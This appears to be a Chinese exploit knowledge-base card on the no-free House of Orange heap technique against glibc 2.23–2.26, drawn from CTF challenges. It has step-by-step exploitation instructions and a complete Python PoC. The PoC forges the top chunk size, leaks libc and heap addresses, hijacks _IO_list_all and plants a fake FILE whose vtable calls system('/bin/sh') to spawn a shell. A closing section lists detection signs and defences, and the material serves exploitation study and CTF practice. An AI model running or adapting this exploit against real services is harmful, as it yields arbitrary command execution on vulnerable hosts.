---
id: binary-pwn-heap-house-of-orange-topchunk-fsop-io-list-all-system
title: 无 free 的经典 House of Orange：堆溢出改 top chunk size 经 sysmalloc 造 unsorted bin，unsorted bin attack 劫持 _IO_list_all 走 FSOP 调 system
type: scenario
domain: binary
path: binary/pwn/heap
technique: house-of-orange-topchunk-sysmalloc-unsortedbin-attack-io-list-all-fsop-system
aliases:
- 经典 House of Orange
- houseoforange_hitcon_2016
- no free house of orange
- top chunk size 伪造
- _IO_list_all FSOP
- smallbin 0x60 fake FILE
tags:
- pwn
- heap
- house-of-orange
- top-chunk
- sysmalloc
- unsorted-bin-attack
- fsop
- io-list-all
- glibc-2.23
cve: []
severity: high
confidence: high
status: verified
affected_versions: glibc 2.23–2.26（原文标注）
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V740
  verified_at: '2026-11-14T08:00:50+08:00'
  notes: 已对照原文与 24 张截图核对：适用版本 glibc 2.23–2.26 按原文标记；top size 页对齐伪造成 0xfa1/0xfc1、add(0x1000) 触发 sysmalloc→unsorted、泄露偏移 libc+0x3c5188/heap-0xc0、new top 改 0x61 进 smallbin 0x60、_IO_list_all-0x10 的 bk、fake FILE（/bin/sh、write_base=0、write_ptr=1、_chain 指向自身、vtable 指向堆上 _IO_jump_t、__overflow=system）均与图01-03/09-20 一致，图19/20 为拿到 shell 与 __libc_system 槽；楚慧杯 nofree 变体（偏移 -0x40、0xFC1、图21-24）与原文一致。修正两处表述：页对齐示例原写 ...3000+0xfa1=...3fa1 有误，已改为按 chunksize 屏蔽低位（...3060+0xfa0=...4000）；vtable 描述由『指向 vtable-0x18』改为指向伪造 _IO_jump_t、+0x18 槽填 system。dedup：与既有 house-of-orange-unsortedbin-io-list-all-fsop-system（有 free/mallopt 造 unsorted）及 peach/fastbin-GOT/malloc_hook 变体均为不同触发或不同后续链，append_scenario 边界成立；dedup 推荐 new、5 个 related。未复跑 exp。
---

## 一句话结论

程序没有 free 功能但存在可溢出到 top chunk 的堆溢出时，先把 top chunk 的 `size` 改成页对齐的较小值（如 `0xfa1`/`0xfc1`），再申请一个大于该值的 chunk，`sysmalloc` 会通过 brk 扩展并把旧 top `_int_free` 进 unsorted bin；随后分割该块泄露 libc/heap，把切出的新 top 伪造成 `0x60` 大小送入 smallbin，并把 old top 的 `bk` 改为 `_IO_list_all-0x10`，下一次 malloc 的 unsorted bin attack 会把 `main_arena+88` 写进 `_IO_list_all`；`main_arena+88+0x68` 的 `_chain` 恰好与 smallbin 0x60 链重叠，指向攻击者伪造的 FILE，vtable 的 `_IO_OVERFLOW` 槽放 `system`，程序 `exit`/malloc 失败走 `_IO_flush_all_lockp` 时执行 `system("/bin/sh")`（hitcon2016 houseoforange 与楚慧杯 nofree 均为此链）。

## 原理

- **top chunk 何时被释放**：`_int_malloc` 在 fastbin/smallbin/unsorted/largebin 都无法满足时尝试切 top chunk；若 top 也不够，进入 `sysmalloc`。`sysmalloc` 用 brk 扩展堆前会检查旧 top：`(old_top == initial_top && old_size == 0) || (old_size >= MINSIZE && prev_inuse(old_top) && (old_end & pagemask)==0 && old_size < nb + MINSIZE)`。通过后按 `_int_free` 把旧 top 释放到 unsorted bin，于是「无 free」的程序获得一个 unsorted chunk。
- **伪造 size 的四个条件**：大于等于 `MINSIZE(0x10)`；`prev_inuse` 位为 1；`size` 按页对齐（旧 top 地址 + size 落在页边界，0x1000 对齐）；`size` 小于本次申请大小 + `MINSIZE`。常见做法是把原 top size（如 `0x20fc1`）砍掉高位，只保留与 top 地址偏移配合的低位（如 `0xfc1`/`0xfa1`，末位 1 为 `prev_inuse`）；sysmalloc 按 `chunksize` 屏蔽低位后计算 `old_top + old_size`，例如 top chunk 起始 `...3060` 配 size `0xfa1`（实际 `0xfa0`）正好落在页边界 `...4000`。
- **申请大小要小于 mmap 阈值**：只有走 brk 的 `sysmalloc` 才会把旧 top 释放进 unsorted bin；超过 mmap 阈值会直接 mmap 新区域，不触发该路径。
- **泄露**：旧 top 进入 unsorted bin 后 `fd/bk` 指向 `main_arena` 附近；切出一个 `0x400` 块后用 show 读其 fd 得 libc 基址（原文偏移 `libc+0x3c5188` 处为 `main_arena+88`）；再 edit/show 该块可读出堆地址（原文 `heap_base = leak - 0xc0`）。
- **unsorted bin attack 改 `_IO_list_all`**：把 unsorted chunk（或其切出的块）的 `bk` 改成 `_IO_list_all - 0x10`；下一次 malloc 将其从 unsorted bin 取出时执行 `bck->fd = unsorted_chunks(av)`，即 `_IO_list_all = main_arena+88`。
- **为什么 smallbin 0x60 能接上**：`main_arena+88` 被当成 `_IO_FILE_plus` 解释时，其 `_chain` 字段位于 `+0x68`，正好与 smallbin[0x60] 的链头重叠。把「新 top」的 size 伪造成 `0x61` 并在其后布置数据，让它按大小归入 smallbin 0x60，`_chain` 就指向这块攻击者可控内存，成为第二个 fake FILE。
- **fake FILE 与 vtable**：fake FILE 需要 `_mode <= 0` 且 `_IO_write_ptr > _IO_write_base`（或 wide_data 条件），`exit` 时 `_IO_flush_all_lockp` 经 vtable 调用 `_IO_OVERFLOW(fp, EOF)`。伪造结构里把 `_IO_write_base=0`、`_IO_write_ptr=1`、`_chain` 指向自身、vtable 指向堆上的 fake `_IO_jump_t`，其 `__overflow`（vtable+0x18）填 `system`，文件结构起始处放 `/bin/sh`，即 `system("/bin/sh")`。
- **成立前提与概率**：glibc 2.23–2.26 没有 vtable 合法性校验；glibc 2.27 起加入 `_IO_vtable_check` 等缓解。`_IO_list_all` 首个被遍历的 `main_arena+88` 假 FILE 的 `_mode` 来自 libc 数据，ASLR 下约 1/2 概率为正导致条件不满足、链表走到我们伪造的 FILE，失败重连即可。

## 触发条件

- glibc 2.23–2.26（原文标注；2.27 起有 vtable check，需换打法）。
- 程序没有 free/delete，但存在能写到 top chunk size 的堆溢出（edit 只限制自报长度、不校验目标 chunk 真实大小）。
- 能控制下一次 malloc 的大小（超过伪造 top size 且小于 mmap 阈值），并能多次 malloc/edit/show 以泄露与布置数据。
- 目标进程会在结束/异常时执行 `_IO_flush_all_lockp`（`exit`、main 返回或 malloc 失败路径）。

## 利用步骤

1. 申请一个小块（如 `add(0x10)`），堆溢出覆盖 top chunk size：`p64(0)*3 + p64(0x21) + p64(0)*3 + p64(0xfa1)`，把原 `0x20fc1` 改成页对齐的 `0xfa1`。
2. `add(0x1000)`：申请大于 `0xfa1`，触发 `sysmalloc` 把旧 top 释放进 unsorted bin。
3. `add(0x400)` 切出 chunk1，show 读 `main_arena+88` 泄露 libc 基址与 `system`、`_IO_list_all` 地址；再 edit/show 读堆地址。
4. 用溢出把切剩下的 new top size 改成 `0x60`（并填满 chunk1），使其在下一次分配的 unsorted 排序中进入 smallbin 0x60；同时把 old top 的 `bk` 改成 `_IO_list_all-0x10`。
5. 在 new top 数据区伪造 `_IO_FILE_plus`：`/bin/sh\0` + `0x61` + `bk` 指向 `_IO_list_all-0x10` + `_IO_write_ptr=1` + `_chain` 指向自身 + vtable 字段指向堆上伪造的 `_IO_jump_t`（如 `heap_base+0x5c8`），其 +0x18（`__overflow`）槽填 `system`。
6. 触发一次 malloc（或 exit）走 `_IO_flush_all_lockp`，`_IO_OVERFLOW` 调 `system("/bin/sh")`；原文 exp 用 `itr()` 进入交互 shell。

## PoC

```python
add(0x10, 'a')
edit(0x40, p64(0)*3 + p64(0x21) + p64(0)*3 + p64(0xfa1))  # 改 top size
add(0x1000, 'b')        # sysmalloc -> old top 进 unsorted bin
add(0x400, 'c'*8)       # 切出 chunk1
show(); libc_base = l64() - 0x3c5188
sys = libc_base + libc.sym['system']
io_list_all = libc_base + libc.sym['_IO_list_all']
edit(0x20, 'd'*0x10); show()
heap_base = u64(p.recvuntil("\x55")[-6:].ljust(8, b"\x00")) - 0xc0

pl  = b'f'*0x400
pl += p64(0) + p64(0x21)
pl += p64(0)*2
pl += b'/bin/sh\x00' + p64(0x61)          # fake smallbin 0x60 FILE 起始
pl += p64(0) + p64(io_list_all - 0x10)    # bk -> _IO_list_all-0x10
pl += p64(0) + p64(1)                     # write_base=0, write_ptr=1
pl += p64(0)*7
pl += p64(heap_base + 0x4F0)              # _chain 指向自身
pl += p64(0)*13
pl += p64(heap_base + 0x4F0 + 0xD8)       # vtable
pl += p64(0)*2 + p64(sys)                 # __overflow = system
edit(0x1000, pl)
p.sendlineafter('Your choice : ', str(1)) # 触发 malloc/FSOP
itr()
```

## 变体与关联

- 同最终 sink 但不同触发：既有 [[binary-pwn-heap-house-of-orange-unsortedbin-io-list-all-fsop-system]] 是程序有正常 free（`mallopt(1,0)` 禁用 fastbin）直接造 unsorted bin，本卡是无 free 时经 top chunk + `sysmalloc` 造 unsorted bin，触发条件与 PoC 不同。
- top chunk 释放后的其他接法：改 fastbin fd 打 GOT/one_gadget 见 [[binary-pwn-heap-house-of-orange-fastbin-got-onegadget]]；只 free 一次时接 `__malloc_hook` 见 [[binary-pwn-heap-house-of-orange-single-free-fastbin-malloc-hook-onegadget]]；接 largebin attack 见 [[binary-pwn-heap-house-of-peach-top-chunk-sysmalloc-largebin]]。
- 无 free 的第二例（nofree，libc 2.23）复用同一 exp 结构，仅堆偏移由 `-0xc0` 改为 `-0x40`。
- 2.27+ 变体需处理 vtable check（`_IO_vtable_check`），可改走 `_IO_str_jumps`/`_IO_wfile_jumps` 等合法 vtable 攻击面。

## 检测与防御

- 检测：堆内存中 top chunk size 与页边界不再匹配、出现 `0xfa1`/`0xfc1` 等页对齐小值；unsorted bin 的 `bk` 指向 libc 全局区（`_IO_list_all` 附近）；`_IO_list_all` 指向 `main_arena` 或堆地址；`_IO_FILE` vtable 指向堆而非 `_IO_file_jumps`。
- 防御：升级 glibc 至含 vtable check 的版本；edit 功能校验目标 chunk 实际大小与索引边界，禁止写到 top chunk；启用堆完整性检查（`MALLOC_CHECK_`、glibc tunables）；对无 free 程序改用隔离分配器。
